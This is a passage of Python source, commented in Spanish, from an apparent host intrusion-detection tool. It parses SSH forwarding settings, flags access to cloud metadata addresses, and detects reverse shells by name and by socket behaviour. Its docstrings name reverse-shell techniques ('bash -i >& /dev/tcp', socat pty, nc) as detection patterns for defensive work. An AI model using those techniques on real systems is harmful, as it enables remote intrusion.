                   "ssh": ttp.ssh_target([str(a) for a in args])[0] or "?", "reverse": False, "wire": True}
    elif hit is not None and wire:
        hit = {**hit, "wire": True}
    return hit


_FWD_KEYS = re.compile(r"^\s*(RemoteForward|DynamicForward|LocalForward|Tunnel|SessionType|RequestTTY)\s*[= ]\s*(.+?)\s*$",
                       re.I)


def _ssh_config_opts(pid: int, args: list, proc_root: str = "/proc", home: str | None = None) -> list[str]:
    """Las opciones de reenvío del ~/.ssh/config (y /etc/ssh/ssh_config) de la cuenta de ese proceso para su destino,
    como si fueran «-o». Ronda 3 (S13): `ssh host` con RemoteForward y SessionType none en el config no era un túnel."""
    import pwd

    from arx.modules import ttp
    _f, valued, host = ttp._ssh_options([str(a) for a in args], want_host=True)
    if not host:
        return []
    host = host.rsplit("@", 1)[-1]
    if home is None:
        try:
            home = pwd.getpwuid(int(_proc_uid_str(pid, proc_root))).pw_dir
        except (KeyError, ValueError):
            home = None
    # verificación final (S13): con `-F fichero`, ssh lee SOLO ese fichero (ni ~/.ssh/config ni /etc/ssh/ssh_config)
    forced = next((v[2:].strip() for v in valued if v[0] == "F"), None)
    if forced and forced != "none":
        base = forced if forced.startswith("/") else os.path.join(_cwd_of(pid, proc_root) or "/", forced)
        files = [(base, os.path.dirname(base))]
    else:
        files = ([(f"{home}/.ssh/config", f"{home}/.ssh")] if home else []) + [("/etc/ssh/ssh_config", "/etc/ssh")]
    out: list[str] = []
    for path, inc_dir in files:
        _ssh_conf_walk(path, inc_dir, host, out, depth=0)
    return out[:16]


def _cwd_of(pid: int, proc_root: str = "/proc") -> str | None:
    try:
        return os.readlink(f"{proc_root}/{pid}/cwd")
    except OSError:
        return None


def _ssh_conf_walk(path: str, inc_dir: str, host: str, out: list, depth: int, active: bool = True) -> bool:
    """Lee un fichero de configuración de ssh: Host, `Match all` / `Match host`, e `Include` (relativo al directorio de
    ese nivel, como ssh), hasta 4 niveles. Devuelve si el bloque activo sigue activo al terminar."""
    import fnmatch
    import glob
    if depth > 4 or len(out) >= 16:
        return active
    try:
        st = os.lstat(path)
        if not os.path.isfile(path) or os.path.islink(path) or st.st_size > (1 << 20):
            return active
        fd = os.open(path, os.O_RDONLY | os.O_NONBLOCK | getattr(os, "O_NOFOLLOW", 0))
        with os.fdopen(fd, encoding="utf-8", errors="replace", newline="\n") as f:
            lines = textlines(f.read(1 << 20))
    except OSError:
        return active

    def matches(pats) -> bool:
        return any(fnmatch.fnmatch(host, p) for p in pats if not p.startswith("!")) and \
            not any(fnmatch.fnmatch(host, p[1:]) for p in pats if p.startswith("!"))
    for line in lines:
        s = line.strip()
        if not s or s.startswith("#"):
            continue
        parts = s.replace("=", " ", 1).split()
        word = parts[0].lower()
        if word == "host":
            active = matches(parts[1:])
        elif word == "match":
            toks = [t.lower() for t in parts[1:]]
            if "all" in toks:
                active = True
            elif toks[:1] in (["host"], ["originalhost"]) and len(parts) > 2:
                active = matches(parts[2].split(","))
            else:
                active = False   # exec, user, localuser…: condiciones que aquí no se evalúan
        elif word == "include" and active:
            for pat in parts[1:]:
                pat = os.path.expanduser(pat) if pat.startswith("~") else pat
                for inc in sorted(glob.glob(pat if pat.startswith("/") else os.path.join(inc_dir, pat)))[:16]:
                    _ssh_conf_walk(inc, inc_dir, host, out, depth + 1, active)
        elif active:
            m = _FWD_KEYS.match(s)
            if m:
                out.append(f"{m.group(1)}={m.group(2)}")
    return active


def _ssh_like(exe: str, argv: list) -> bool:
    """¿Merece mirar si es el cliente SSH? Por nombre, o un ejecutable con opciones de ssh (barato: sin leer el fichero)."""
    base = os.path.basename(exe or "")
    if base in ("ssh", "autossh", "dbclient"):
        return True
    return any(str(a)[:2] in ("-R", "-D", "-L", "-N", "-f", "-p", "-o", "-w") for a in argv[1:8]) or \
        os.path.basename(str(argv[0] if argv else "")) == "ssh"


def _note_ssh_port(pid: int, argv: list, proc_root: str = "/proc") -> None:
    from arx.modules import netnew, ttp
    try:
        uid = int(_proc_uid_str(pid, proc_root))
    except ValueError:
        return
    _host, port = ttp.ssh_target([str(a) for a in argv])
    if port:
        netnew.note_ssh_port(uid, port)


def _tool_context(pid: int, tool: dict, services, proc_root: str = "/proc") -> dict:
    """Quién ejecuta la herramienta y qué gravedad tiene por eso: la cuenta con la que se ENTRÓ (loginuid: sobrevive a
    sudo y a un exploit), o el servicio. Quien administra puede estar auditando su servidor: se avisa, no se actúa. Lo
    de un contenedor lo juzga containers; un servicio que ya estaba al sellar es del administrador."""
    from arx.modules import intrusion
    cg = _proc_cgroup(pid)
    if _in_a_container(cg, pid):
        return {"skip": True}
    try:
        with open(f"{proc_root}/{pid}/loginuid", encoding="ascii", newline="\n") as f:
            luid = f.read().strip()
    except OSError:
        luid = ""
    unit = _unit_of_pid(str(pid)) if not luid or luid == "4294967295" else None
    if unit and unit in set(services or ()):
        return {"skip": True}
    if luid and luid != "4294967295":
        ctx, uid = "session", luid
    else:
        ctx, uid = ("service" if unit else "other"), _proc_uid_str(pid, proc_root)
    try:
        import pwd
        user = pwd.getpwuid(int(uid)).pw_name
    except (KeyError, ValueError, TypeError):
        user = None
    priv = intrusion.privilege(user) if user else "unknown"
    who = (tr("session of {user}", user=user) if ctx == "session" else
           tr("service {unit} as {user}", unit=unit, user=user or "?") if ctx == "service" else
           tr("run as {user}", user=user or "?"))
    out = {**tool, "context": ctx, "user": user, "who": who, **({"unit": unit} if unit else {})}
    if priv in ("root", "admin"):
        out["sev"], out["unambiguous"] = "med", False
        out["alert_reason"] = tr("an administrator ran it (an audit of their own server?): alert only. If it was not "
                                 "you, that account is compromised")
    return out


def _proc_uid_str(pid: int, proc_root: str = "/proc") -> str:
    try:
        with open(f"{proc_root}/{pid}/status", encoding="utf-8", errors="replace", newline="\n") as f:
            for line in f:
                if line.startswith("Uid:"):
                    return line.split()[1]
    except OSError:
        pass
    return ""


def _stdio_shells(rows: list[dict], scan: dict) -> dict[tuple, dict]:
    """W3: shells remotas por COMPORTAMIENTO, no por nombre. (exe, ip, puerto) → {pids, rule}:
    · «stdio»: dos o más de fd 0/1/2 son el mismo socket saliente (bash -i >& /dev/tcp, os.dup2 en Python, open(STDIN,
      ">&S") en Perl, proc_open en PHP…);
    · «pty»: el dueño del socket retiene /dev/ptmx y algún descendiente directo tiene su entrada/salida en /dev/pts
      (pty.spawn, socat …pty, muchos implantes)."""
    stdio, ptmx, pts = scan.get("stdio") or {}, scan.get("ptmx") or set(), scan.get("pts") or set()
    out: dict[tuple, dict] = {}
    children: dict[int, list[int]] | None = None
    for c in rows:
        pid, inode = c.get("pid"), c.get("inode")
        if not isinstance(pid, int) or not inode:
            continue
        fds = stdio.get(pid) or {}
        rule = "stdio" if sum(1 for v in fds.values() if v == inode) >= 2 else None
        if rule is None and pid in ptmx and pts:
            if children is None:
                children = {}
                for p in pts:
                    pp = _proc_ppid(p)
                    if pp:
                        children.setdefault(pp, []).append(p)
            if children.get(pid):
                rule = "pty"
        if rule:
            key = (c.get("exe"), c.get("remote_ip"), c.get("remote_port"))
            entry = out.setdefault(key, {"pids": set(), "rule": rule})
            entry["pids"].add(pid)
    return out


def _loopback(ip: str) -> bool:
    return ip.startswith("127.") or ip in ("::1", "::ffff:127.0.0.1")


_INTERNAL_NETS = ("10.0.0.0/8", "172.16.0.0/12", "192.168.0.0/16", "100.64.0.0/10", "169.254.0.0/16",
                  "fc00::/7", "fe80::/10")
# 0.1.2 · cobertura-red (revisión 0.1.2, 06-H2): el servicio de metadatos de la nube está en una dirección de enlace
# local, pero NO es una máquina vecina: entrega las credenciales de la máquina. Hablar con él no se rebaja como «interno».
_METADATA_ADDRS = frozenset({"169.254.169.254", "169.254.170.2", "169.254.170.23", "100.100.100.200", "192.0.0.192",
                             "169.254.0.23", "fd00:ec2::254", "fd00:ec2::23"})


def _private(ip: str) -> bool:
    """Red interna (RFC 1918, CGNAT, ULA, enlace local): donde viven las redes de contenedores y de Kubernetes."""
    import ipaddress
    try:
        a = ipaddress.ip_address(ip.removeprefix("::ffff:"))
    except ValueError:
        return False
    if str(a) in _METADATA_ADDRS:
        return False
    return any(a in ipaddress.ip_network(n) for n in _INTERNAL_NETS if ipaddress.ip_network(n).version == a.version)


# Revisión de la fase 1: la regla «pty» también describe a los agentes de sesión remota legítimos (AWS Session
# Manager, Teleport): socket saliente + /dev/ptmx + un hijo en /dev/pts, y como servicio salían críticos y se
# suspendían (la sesión del administrador congelada una hora). Se exceptúan esos nombres SOLO si el binario es de un
# paquete; y lo que alguien acepte (`remote_agents`) no vuelve a salir.
_REMOTE_AGENTS = {"ssm-session-worker", "amazon-ssm-agent", "teleport", "google_guest_agent", "waagent"}
_known_agents: set = set()


def set_known_agents(items) -> None:
    global _known_agents
    _known_agents = set(items or ())


def _remote_agent(exe: str, pids=()) -> bool:
    from arx.modules import exeid
    if any(exeid.another(p, exe) for p in pids):
        return False
    if exe in _known_agents:
        return True
    if os.path.basename(exe or "") not in _REMOTE_AGENTS:
        return False
    if exe.startswith("/snap/"):
        return True
    from arx.modules import provenance
    try:
        return bool(provenance.package_of(exe))
    except Exception as _err:  # noqa: BLE001 - sin respuesta del gestor de paquetes no se exceptúa nada
        vitals.swallowed("sensors._remote_agent", _err)
        return False


def detect_reverse_shell(owners: list[dict] | None = None,
                         listen_ports: set[int] | None = None, scan: dict | None = None) -> list[dict]:
    """Shell/nc que posee una conexión TCP establecida SALIENTE = reverse shell.

    Correlación conexión→proceso vía `recon.connection_owners` (inode de socket →
    /proc/<pid>/exe). Nunca señala loopback ni las IPs propias del host. Solo cuentan
    las conexiones SALIENTES (puerto local efímero, no de escucha): una conexión
    ENTRANTE a un listener — aunque lo sirva nc — es un bind shell/servicio, no un
    reverse shell (el puerto nuevo en escucha ya lo caza el sensor de puertos, L4).
    Una alerta por canal C2 (exe · ip:puerto), con pid y exe para que la respuesta
    pueda bloquear el canal y suspender solo el proceso dueño.
    """
    owners = recon.connection_owners(all_netns=True) if owners is None else owners
    own = recon.local_ips()
    if listen_ports is None:
        listen_ports = set()
        for p in recon.collect_ports():
            try:
                listen_ports.add(int(str(p.get("local", "")).rsplit(":", 1)[-1]))
            except (ValueError, IndexError):
                continue
    channels: dict[tuple, list] = {}
    outbound = []
    for c in owners:
        exe = c.get("exe")
        ip = c.get("remote_ip", "")
        boxed = bool(c.get("netns"))  # W2: de otro espacio de red (un contenedor con red propia)
        if not exe or c.get("state") != "ESTABLISHED" or not ip or (_loopback(ip) if boxed else ip in own):
            continue
        if c.get("inbound") if boxed else c.get("local_port") in listen_ports:
            continue  # conexión ENTRANTE a un listener: no es un reverse shell saliente
        outbound.append(c)
        if exe.rsplit("/", 1)[-1] not in SHELL_EXES:
            continue
        if boxed and _private(ip):
            continue  # `nc -z db 5432` de un healthcheck entre contenedores; por comportamiento (stdio) sí cuenta
        # un canal, todos sus dueños: un hijo que hereda el socket también debe suspenderse
        channels.setdefault((exe, ip, c.get("remote_port")), []).append(c.get("pid"))
    by_behaviour = _stdio_shells(outbound, recon.last_socket_scan() if scan is None else scan)
    from arx.modules import execwatch  # perezoso: el nacimiento distingue al dueño de un pid reutilizado
    events: list[dict] = []
    for (exe, ip, port), pids in channels.items():
        pids = sorted({p for p in pids if isinstance(p, int)})
        # B52: con su nacimiento, la respuesta sigue al dueño aunque haga exec a otro programa con el socket
        births = {str(p): st[1] for p in pids if (st := execwatch._stat(p))}
        events.append({
            "sev": "crit", "kind": "reverse_shell",
            "detail": tr("shell with an outbound connection: {exe} → {ip}:{port} (pid {v})",
                         exe=exe, ip=ip, port=port, v=', '.join(map(str, pids)) or '?'),
            "why": tr("a shell owning an outbound network socket is the C2 signature of a reverse "
                      "shell: nobody legitimate does this"),
            # 0.1.2 (02-H3): la regla con la que el sensor lo vio, como en la rama por comportamiento: es la prueba que
            # el operador IA puede citar (sin ella, el techo de su certeza era 60 hasta pedir una herramienta)
            "target": {"ip": ip, "port": port, "exe": exe, "pids": pids, "rule": "shell",
                       **({"births": births} if births else {})},
            # la huella no incluye el pid (cambia entre barridos); el canal C2 sí es estable
            "fp_key": f"reverse_shell|{exe}|{ip}:{port}",
        })
    for (exe, ip, port), info in by_behaviour.items():
        if (exe, ip, port) in channels:
            continue  # ya avisado por nombre (bash, nc, socat): un canal, un aviso
        if info["rule"] == "pty" and _remote_agent(exe, info["pids"]):
            continue
        pids = sorted(info["pids"])
        where, sev = _revshell_context(pids[0])
        births = {str(p): st[1] for p in pids if (st := execwatch._stat(p))}
        detail = (tr("process with its input and output on an outbound connection: {exe} → {ip}:{port} (pid {v}; {where})",
                     exe=exe, ip=ip, port=port, v=", ".join(map(str, pids)), where=where) if info["rule"] == "stdio" else
                  tr("terminal relay over an outbound connection: {exe} → {ip}:{port} (pid {v}; {where})",
                     exe=exe, ip=ip, port=port, v=", ".join(map(str, pids)), where=where))
        events.append({
            "sev": sev, "kind": "reverse_shell", "detail": detail,
            "why": tr("a program whose input and output are a connection to the outside is a remote shell, whatever "
                      "its name (python, perl, php, node…): legitimate programs do not do this"),
            "target": {"ip": ip, "port": port, "exe": exe, "pids": pids, "rule": info["rule"],
                       **({"births": births} if births else {})},
            "fp_key": f"reverse_shell|{exe}|{ip}:{port}",
            # un relé de terminal se puede aceptar (un agente de acceso remoto tuyo); stdio sobre un socket, nunca
            **({"set": "remote_agents", "item": exe} if info["rule"] == "pty" else {}),
        })
    return events
